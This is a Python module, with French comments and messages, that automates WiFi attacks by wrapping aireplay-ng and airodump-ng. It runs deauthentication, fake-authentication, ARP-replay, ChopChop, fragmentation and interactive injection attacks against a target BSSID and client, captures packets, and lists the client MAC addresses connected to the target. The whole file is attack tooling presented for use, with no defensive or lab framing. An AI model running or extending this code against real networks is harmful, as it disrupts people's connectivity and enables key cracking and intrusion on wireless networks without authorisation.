#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Module d'attaque WiFi avancé
"""

import subprocess
import time
import os
import signal
import threading
from threading import Thread, Lock

class WiFiAttacker:
    """Attaquant WiFi avancé avec plusieurs méthodes"""
    
    def __init__(self, interface):
        self.interface = interface
        self.attack_running = False
        self.lock = Lock()
        self.processes = []
        
    def deauth_attack(self, target_bssid, client_mac=None, duration=30):
        """Attaque de déauthentification"""
        print(f"💥 Démarrage de l'attaque de déauthentification sur {target_bssid}")
        
        try:
            if client_mac:
                # Attaque dirigée contre un client spécifique
                cmd = [
                    'aireplay-ng',
                    '--deauth', '0',
                    '-a', target_bssid,
                    '-c', client_mac,
                    self.interface
                ]
            else:
                # Attaque de broadcast
                cmd = [
                    'aireplay-ng',
                    '--deauth', '0',
                    '-a', target_bssid,
                    self.interface
                ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter l'attaque
            process.terminate()
            process.wait()
            
            print("✅ Attaque de déauthentification terminée")
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque de déauthentification: {e}")
    
    def fake_auth_attack(self, target_bssid, duration=30):
        """Attaque d'authentification factice"""
        print(f"🎭 Démarrage de l'attaque d'authentification factice sur {target_bssid}")
        
        try:
            cmd = [
                'aireplay-ng',
                '--fakeauth', '0',
                '-a', target_bssid,
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter l'attaque
            process.terminate()
            process.wait()
            
            print("✅ Attaque d'authentification factice terminée")
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque d'authentification factice: {e}")
    
    def arp_replay_attack(self, target_bssid, client_mac, duration=30):
        """Attaque ARP replay"""
        print(f"🔄 Démarrage de l'attaque ARP replay sur {target_bssid}")
        
        try:
            cmd = [
                'aireplay-ng',
                '--arpreplay',
                '-b', target_bssid,
                '-h', client_mac,
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter l'attaque
            process.terminate()
            process.wait()
            
            print("✅ Attaque ARP replay terminée")
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque ARP replay: {e}")
    
    def chopchop_attack(self, target_bssid, client_mac, duration=30):
        """Attaque ChopChop"""
        print(f"🔪 Démarrage de l'attaque ChopChop sur {target_bssid}")
        
        try:
            cmd = [
                'aireplay-ng',
                '--chopchop',
                '-b', target_bssid,
                '-h', client_mac,
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter l'attaque
            process.terminate()
            process.wait()
            
            print("✅ Attaque ChopChop terminée")
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque ChopChop: {e}")
    
    def fragmentation_attack(self, target_bssid, client_mac, duration=30):
        """Attaque de fragmentation"""
        print(f"🧩 Démarrage de l'attaque de fragmentation sur {target_bssid}")
        
        try:
            cmd = [
                'aireplay-ng',
                '--fragment',
                '-b', target_bssid,
                '-h', client_mac,
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter l'attaque
            process.terminate()
            process.wait()
            
            print("✅ Attaque de fragmentation terminée")
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque de fragmentation: {e}")
    
    def interactive_attack(self, target_bssid, client_mac, duration=30):
        """Attaque interactive"""
        print(f"🎯 Démarrage de l'attaque interactive sur {target_bssid}")
        
        try:
            cmd = [
                'aireplay-ng',
                '--interactive',
                '-b', target_bssid,
                '-h', client_mac,
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter l'attaque
            process.terminate()
            process.wait()
            
            print("✅ Attaque interactive terminée")
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque interactive: {e}")
    
    def start_capture(self, target_bssid, channel, output_file):
        """Démarrer la capture de paquets"""
        print(f"📡 Démarrage de la capture sur {target_bssid} (canal {channel})")
        
        try:
            cmd = [
                'airodump-ng',
                '--bssid', target_bssid,
                '--channel', str(channel),
                '--write', output_file,
                '--output-format', 'cap',
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(process)
            
            return process
            
        except Exception as e:
            print(f"❌ Erreur lors du démarrage de la capture: {e}")
            return None
    
    def stop_all_attacks(self):
        """Arrêter toutes les attaques"""
        print("⏹️ Arrêt de toutes les attaques...")
        
        for process in self.processes:
            try:
                process.terminate()
                process.wait(timeout=5)
            except:
                try:
                    process.kill()
                except:
                    pass
        
        self.processes.clear()
        self.attack_running = False
        print("✅ Toutes les attaques arrêtées")
    
    def get_clients(self, target_bssid):
        """Obtenir la liste des clients connectés"""
        try:
            # Utiliser airodump-ng pour obtenir les clients
            cmd = [
                'airodump-ng',
                '--bssid', target_bssid,
                '--output-format', 'csv',
                '--write', '/tmp/clients',
                self.interface
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(10)  # Attendre 10 secondes
            process.terminate()
            process.wait()
            
            # Analyser les résultats
            clients = []
            csv_file = '/tmp/clients-01.csv'
            
            if os.path.exists(csv_file):
                with open(csv_file, 'r') as f:
                    lines = f.readlines()
                
                for line in lines:
                    if line.strip() and ',' in line:
                        parts = line.split(',')
                        if len(parts) >= 6:
                            station_mac = parts[0].strip()
                            if station_mac and station_mac != 'Station MAC' and 'BSSID' not in line:
                                client = {
                                    'mac': station_mac,
                                    'first_seen': parts[1].strip(),
                                    'last_seen': parts[2].strip(),
                                    'power': parts[3].strip(),
                                    'packets': parts[4].strip(),
                                    'bssid': parts[5].strip()
                                }
                                clients.append(client)
            
            return clients
            
        except Exception as e:
            print(f"❌ Erreur lors de la récupération des clients: {e}")
            return []
    
    def list_clients(self, clients):
        """Lister les clients connectés"""
        if not clients:
            print("❌ Aucun client trouvé")
            return
        
        print("\n👥 Clients connectés:")
        print("-" * 60)
        print(f"{'MAC':<18} {'Power':<8} {'Packets':<10} {'First Seen':<12}")
        print("-" * 60)
        
        for client in clients:
            mac = client['mac']
            power = client['power']
            packets = client['packets']
            first_seen = client['first_seen']
            
            print(f"{mac:<18} {power:<8} {packets:<10} {first_seen:<12}")
        
        print("-" * 60)
        print(f"Total: {len(clients)} clients\n")
